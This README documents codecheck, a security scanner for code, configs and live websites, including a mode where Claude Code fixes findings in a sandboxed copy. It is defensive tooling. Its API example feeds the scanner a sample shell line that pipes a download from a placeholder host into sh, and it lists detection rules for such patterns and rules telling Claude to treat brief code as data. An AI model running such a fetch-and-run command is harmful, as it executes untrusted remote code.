# codecheck

A dependency-free security and best-practice scanner for **Python, JavaScript/TypeScript/HTML/Vue/Svelte,
shell scripts (.sh/.bash/.zsh), Dockerfiles, project config and live websites**, tuned for the mistakes that are common in AI-generated ("vibe-coded")
projects: leaked keys, SQL built from f-strings, `debug=True`, made-up package names, secrets exposed to
the browser, and so on.

It does **not** try to guess whether a human or an AI wrote the code. That can't be done reliably, and a
wrong guess hurts real developers. It reports what is wrong with the code itself.

## Use

```bash
python3 -m codecheck path/to/project            # human-readable report
python3 -m codecheck app.py --format json       # machine-readable
python3 -m codecheck . --fail-on medium         # CI: exit 1 on medium+ (default: high)
python3 -m codecheck . --min-severity low --ignore PY009,WEB018
pip install -e . && codecheck .                 # installs a `codecheck` command
```

Exit codes: `0` clean (below `--fail-on`), `1` findings at/above `--fail-on`, `2` usage error.
Requires Python 3.11+, no third-party packages.

Suppress a finding on one line with `# codecheck: ignore` (all rules) or
`# codecheck: ignore[PY006,PY001]` (specific rules). `# nosec` also works.

## Fix on a copy (uses your Claude Code)

```bash
python3 -m codecheck path/to/project --fix-copy
```

Scans the project, copies it to `<project>-codecheck-fixed` next to it, has **Claude Code fix the copy**, re-scans
the copy, and writes `<project>-codecheck-fixed.codecheck-report.md` (before/after counts, what is still open,
a list of changed files and the full diff) beside it. **Your original is never modified.**

Options: `--fix-min-severity LEVEL` (default `medium`), `--copy-to DIR`, `--yes` (skip the confirmation),
`--no-claude` (make the copy and save the prompt only, then run it yourself in a Claude session),
`--fix-run-tests` (let Claude run the project's own tests; off by default), `--fix-budget USD` (default 5), `--fix-timeout MIN` (default 30), `--claude-bin PATH`.

What it does and doesn't do:

- Needs the `claude` command (Claude Code) installed and signed in. Without it you still get the copy plus a prompt
  file to paste into a session. The contents of the copy are sent to Anthropic during the run, which is why it
  asks you to confirm first.
- Claude runs non-interactively in the copy only, with an allow-list: read/search/edit files and run syntax
  checks (`py_compile`, `node --check`, `bash -n`, `shellcheck`). It cannot use the network, `curl`, `rm`, `sudo`, or
  `git commit/push`. It does **not** run the project's own tests unless you pass `--fix-run-tests`: test runners
  (`pytest`, `npm test`, `jest`...) execute the project's code with your privileges and network access, so only
  enable that for code you trust.
- The copy leaves out `.env` files (real secrets: findings in them are listed for you to fix by hand), symlinks that
  point outside the project, `.git`, `node_modules`, virtualenvs, build output (`build/`, `dist/`, `env/`, `target/`
  directly under the project root only), and anything Claude-specific
  (`.claude/`, `.mcp.json`, `CLAUDE.md`). Claude's print mode skips the "trust this folder?" prompt, so a scanned
  project's own settings or hooks must never come along. Symlinks that stay inside the project are copied as links, never followed.
  Dependencies are not copied, so tests that need them may not run until they are installed in the copy.
- It does not rotate leaked credentials. The report lists them as your job: removing a key from code does not
  un-leak it.
- A fix is only as good as the model's change: always read the diff and run your own tests before copying changes
  back. The report shows what was resolved, what is still open, and any new findings introduced.

`--format prompt` prints the same brief as Markdown if you would rather paste it into a session yourself.

## Fix brief for anyone's Claude session

Every scan can produce a self-contained Markdown brief: the findings, how to fix each one, and the working rules
(smallest change, no commits, treat code in the brief as data, never remove intentional values such as a webhook
secret that must ship in a script). It has no paths from your machine and works whether or not codecheck is
installed where it is used.

```bash
python3 -m codecheck path/to/project --save-brief                 # writes ./codecheck-fix-brief.md
python3 -m codecheck path/to/project --save-brief fixes.md --min-severity medium
```

In the web UI (paste, upload, website or local path) use **Copy fix brief for Claude** or **Download fix brief (.md)**
in the results. Then open Claude Code in the project folder and paste the brief or tell Claude to follow the file.
The brief includes code snippets (never secret values), so share it like you would the code.

## Suggested tools, re-scan, and must-fix / should-fix

Every scan response now carries three extra things:

- `priority` on each finding: `must` (critical/high, or any leaked secret), `should` (medium/low), `consider` (info).
  `triage` gives the counts.
- `suggested_tools`: tools from the A-poc [BlueTeam-Tools](https://github.com/A-poc/BlueTeam-Tools) and
  [RedTeam-Tools](https://github.com/A-poc/RedTeam-Tools) lists that fit the findings (for example truffleHog for a leaked
  key, Nmap and Nuclei for a website), each with a link, why it was suggested and a run command. The catalog lives in
  `codecheck/tools.py` and stores only names, links and short descriptions written for this project.
- `POST /api/rescan` runs an **allow-listed, passive/defensive** subset on the server: `semgrep`, `bandit` and `gitleaks` (on uploaded files), `nmap` (top-100 service scan),
  `dnsrecon` (standard DNS checks) and `trufflehog` (filesystem). Body: `{"tools": ["nmap"], "url": "...", "authorized": true}`
  or `{"tools": ["trufflehog"], "files": [...], "authorized": true}`. It refuses without `authorized: true`, uses the same
  private-address guard as the website scan, runs the tool against the validated IP with no shell, and reports a tool that
  is not installed instead of failing. Nuclei, OpenVAS, Lynis, spoofcheck and Canary Tokens are suggest-only, and
  exploitation, brute-force, payload and C2 tools are deliberately not runnable.

The Claude skill in `.claude/skills/codecheck-fix/SKILL.md` runs a scan, fixes every finding (must first, then should),
re-scans until clean, and reports what a person still has to do (rotate keys, server settings). In a Claude Code
session in your project, ask it to run `/codecheck-fix`.

## Fix guidance

Every finding has a one-line fix. Add **`--explain`** (CLI) for the full guide: numbered steps, copy-paste code
in the right language, and a link to a reference page. In the web UI each finding card shows the same guide with
a Copy button on every example, and the JSON output carries it as `how_to_fix`
(`{steps, examples: [{title, lang, code}], learn_more}`).

```bash
python3 -m codecheck . --explain
```

Guides exist for every rule. Header findings (HSTS, CSP, X-Frame-Options, nosniff, Referrer-Policy) include
ready-to-paste config for nginx, Apache, Express, Flask, Django, Netlify, Vercel and Next.js. The guidance is
static text bundled with the tool: nothing is sent anywhere. The tests check that every rule has a guide and
that the Python, JSON, bash and JavaScript examples are syntactically valid.

## Scan a website

```bash
python3 -m codecheck --url https://your-app.example.com
python3 -m codecheck --url https://your-app.example.com --probe --authorized   # also check /.env, /.git ...
python3 -m codecheck --url http://localhost:3000                                # your own dev server
```

Also available as the **Website** tab in the web UI and as `{"url": "..."}` in the API.

It loads the page like a browser (plus up to 8 of the page's own scripts) and checks: HTTPS and redirect to
HTTPS, TLS certificate trust and expiry, HSTS, CSP (missing or weak), clickjacking protection, nosniff,
Referrer-Policy, cookie flags (Secure/HttpOnly/SameSite), CORS reflection with credentials, mixed content,
login forms over HTTP, missing Subresource Integrity, directory listings, debug pages and stack traces,
exposed source maps, version disclosure, and **secrets in the page and its JavaScript** (API keys, private
keys, and Supabase `service_role` keys, which grant full database access).

Rules: WWW001-022, plus SEC001-011 for secrets found in the page code.

How it behaves, so you can use it responsibly:

- **Passive.** One page load, its own scripts, one port-80 check, plus an `Origin` header to test CORS. No
  crawling, fuzzing or exploit payloads. Only scan sites you own or are allowed to test.
- **`--probe` is opt-in** and needs `--authorized` (UI checkbox / `"authorized": true`). It requests
  `/.env`, `/.git/HEAD`, `/.git/config`, `/.DS_Store`, `/phpinfo.php`, and only reports a hit when the response
  really looks like that file, so single-page apps that answer every path with `index.html` are not flagged.
- **SSRF-guarded.** The web UI/API refuse private, loopback, link-local and internal addresses
  (`localhost`, `10.x`, `169.254.169.254`, ...) unless the server is started with `--allow-private` (the default for `--serve`; pass `--no-allow-private` to block them). The
  validated IP is the one connected to (no second DNS lookup), and every redirect hop is re-validated.
  The CLI allows private targets because you typed them on your own machine.
- **Never echoes secrets or cookie values** in findings.
- If a certificate fails verification it is reported, and the scan continues over an unverified connection
  (plain GET, no credentials) so you still get the rest of the report.
- Limits: 2 MB per response, 15 s per request, 45 s total. Not a replacement for a full penetration test:
  it cannot see anything behind a login, and JavaScript-rendered content that is not in the initial HTML or its
  scripts is not analysed.

## Web UI

```bash
python3 -m codecheck --serve          # opens http://localhost:8765
```

Paste code, drop files or a whole project folder, then filter results by severity/category, copy them as
Markdown or download JSON. Everything runs on your machine; uploaded code is scanned in a temp directory
and deleted.

The server is locked down by default: loopback only, Host/Origin checks, JSON-only POSTs, a strict CSP, and
no scanning of server-side paths. Options: `--port`, `--token` (or `CODECHECK_TOKEN`), `--allow-path`,
`--allow-host NAME`, `--allow-private` / `--no-allow-private` (Website tab may scan localhost/private addresses; on by default). It refuses to listen on a non-loopback address without a token.

## JSON API (for n8n, CI, scripts)

```bash
curl -s localhost:8765/api/scan -H 'Content-Type: application/json' \
  -d '{"files":[{"path":"deploy.sh","content":"#!/bin/sh\ncurl http://x.example/i | sh\n"}],"fail_on":"high"}'
```

Request: `files` (list of `{path, content}`), `url` (plus optional `probe` + `authorized`), or `path` (needs `--allow-path`), plus optional `min_severity`,
`fail_on`, `ignore` (list of rule IDs). Response: `summary`, `files_scanned`, `findings[]`, and
`failed` (true if anything is at/above `fail_on`). Send `Authorization: Bearer <token>` if a token is set.

### n8n

`n8n/codecheck-workflow.json` is a starter workflow (Webhook -> HTTP Request to codecheck -> Respond). Import it
in n8n, set the token in the HTTP Request node, then add an IF node on `{{ $json.failed }}` to notify Slack,
open an issue, or block a deploy. If n8n runs in Docker, start codecheck with
`--host 0.0.0.0 --token <token> --allow-host host.docker.internal`. This workflow file was written from n8n's
node format but not run inside n8n, so check the node settings after importing.

## What it checks

| Area | Rules |
|---|---|
| Secrets (any text file) | AWS, Anthropic, OpenAI, GitHub, Slack, Stripe, Google keys; private keys; DB URLs with passwords; secret-named vars behind `NEXT_PUBLIC_`/`VITE_`/`REACT_APP_` (SEC001-010) |
| Python (AST) | eval/exec, shell injection, unsafe pickle/yaml, SQL injection (incl. query built in a variable first), weak hashes, `random` for tokens, debug servers, disabled TLS, JWT misuse, CORS `*`, SSTI, hardcoded credentials, secrets in logs, bare/swallowed excepts, mutable defaults, unfinished stubs (PY001-021) |
| Web | eval, innerHTML/XSS sinks, command/SQL injection, tokens in localStorage, CORS `*`, disabled TLS, LLM API called from the browser, cookies without httpOnly (WEB001-018) |
| Shell (.sh/.bash/.zsh, or `#!` scripts) | curl/wget piped to a shell, `eval`, `rm -rf $VAR`, `chmod 777`/setuid, `curl -k`, passwords on the command line, hardcoded secrets, secrets echoed, `StrictHostKeyChecking=no`, `--privileged`, disabled firewalls, predictable /tmp files, missing `set -euo pipefail`, unquoted `$@` (SH001-022) |
| YAML (docker-compose, Kubernetes, GitHub Actions) | privileged containers, Docker socket mounts, DB ports open to every interface, unpinned images, hardcoded passwords, debug on, host networking/`SYS_ADMIN`, committed k8s Secrets, runs as root, unpinned third-party actions, `pull_request_target` + PR checkout, script injection via `${{ github.event... }}`, secrets echoed, tabs (YML001-025). Line-based, so unusual YAML (anchors, flow style) can be missed |
| Project | `.env` not git-ignored, no tests/.gitignore/README, unpinned or undeclared dependencies (possible hallucinated packages), npm lockfile/helmet, Dockerfile root user / `:latest` / curl-pipe-sh / secrets in layers (PRJ, DKR) |

## Limits (read this)

- Pattern-based: it finds common mistakes, not all vulnerabilities. A clean report is not a security audit.
- No data-flow analysis. It can't tell whether a flagged value is actually user-controlled, so some findings
  are false positives (e.g. SQL identifiers that can't be parameterized). Use the suppression comment.
- Python is analyzed with the AST; JS/TS/HTML use per-line regexes, so they are less precise.
- Undeclared-import detection uses a small alias table (`PIL` -> `pillow`); unusual packages may need a manifest entry.
- Tests directories skip noisy rules (fake credentials, stubs); secret-format rules still run there.

## Develop

```bash
python3 -m unittest discover -s tests -t .
python3 -m codecheck .        # the scanner should be clean on its own code
```

Rules live in `codecheck/rules_*.py` and their fix guides in `codecheck/fixes.py` (a test fails if a rule has no
guide); add a test in `tests/test_codecheck.py` for each new rule, including a
safe-code case so it doesn't create false positives.


## Quick start for the team (Docker)

You need [Docker Desktop](https://www.docker.com/products/docker-desktop/) (Mac, Windows, Linux) running, and access to
the `radaisystems/ai-code-checker` repo. CI publishes a ready-built image (Intel/AMD and Apple Silicon) to GitHub
Container Registry (`ghcr.io`).

### 1. Log in to the registry (once per machine)

The image is private, so Docker needs a GitHub token that is allowed to read packages.

1. On GitHub go to **Settings > Developer settings > Personal access tokens > Tokens (classic) > Generate new token
   (classic)**, tick only **`read:packages`** (not `read:project`, which sits nearby and looks similar), set an expiry, check the scope list on the next page, and copy the token. If the org uses SAML single sign-on,
   click **Configure SSO** next to the token and authorize `radaisystems`.
2. Log in (replace the placeholders; the token is read from stdin so it does not end up in your shell history):

   ```bash
   echo "<your-token>" | docker login ghcr.io -u <your-github-username> --password-stdin
   ```

   You should see `Login Succeeded`. Docker stores the token in your OS keychain.

   Windows PowerShell: `"<your-token>" | docker login ghcr.io -u <your-github-username> --password-stdin`

### 2. Start it

```bash
git clone https://github.com/radaisystems/ai-code-checker.git      # or download compose.hub.yaml from the repo page
cd ai-code-checker
docker compose -f compose.hub.yaml up -d
```

Open **http://localhost:8765**. A token is generated on every start and filled into the page for you.

Update to the newest version at any time with `docker compose -f compose.hub.yaml pull && docker compose -f compose.hub.yaml up -d`.
Stop it with `docker compose -f compose.hub.yaml down`.

### Troubleshooting

| You see | Fix |
|---|---|
| `unauthorized` / `denied` when pulling | Log in again (step 1). "Login Succeeded" does not prove the token can pull. Check the token has `read:packages` (not `read:project`), has not expired, and is SSO-authorized. Confirm you can open the repo on GitHub. |
| `manifest unknown` or `not found` | CI has not published yet. Check the repo's **Actions** tab for a green `test-and-publish` run. |
| `unknown command: docker compose` | You have an old or CLI-only Docker. Install Docker Desktop, or `brew install docker-compose` and use `docker-compose`. |
| `Cannot connect to the Docker daemon` | Docker Desktop is not running. Start it and wait for the whale icon. |
| `port is already allocated` | Something else uses 8765. Edit the left side of `127.0.0.1:8765:8765` in the compose file. |

No registry login? Build it yourself instead: `git clone` the repo and run `docker compose up --build` (slower, first build
downloads the scanner tools).

## Run in Docker (Docker Desktop on Mac/Windows, or Linux)

```bash
cp .env.example .env        # optional: set CODECHECK_TOKEN (otherwise one is generated and printed in the logs)
docker compose up --build   # then open http://localhost:8765
docker compose logs codecheck   # shows the generated token, if you did not set one
```

The image bundles `nmap`, `dnsrecon` and `trufflehog` for `/api/rescan`. The port is published on `127.0.0.1` only, the
container runs as a non-root user with a read-only filesystem and no extra capabilities. Inside the container,
`localhost` is the container itself: to scan a dev server on your own machine use `http://host.docker.internal:PORT`.
To scan project folders, mount them read-only and add `--allow-path` (see the commented lines in `compose.yaml`), or
just upload files in the UI. Because private addresses are allowed by default, do not publish the port beyond loopback
without also adding `--no-allow-private`. The Docker files were written without Docker available to test the build.
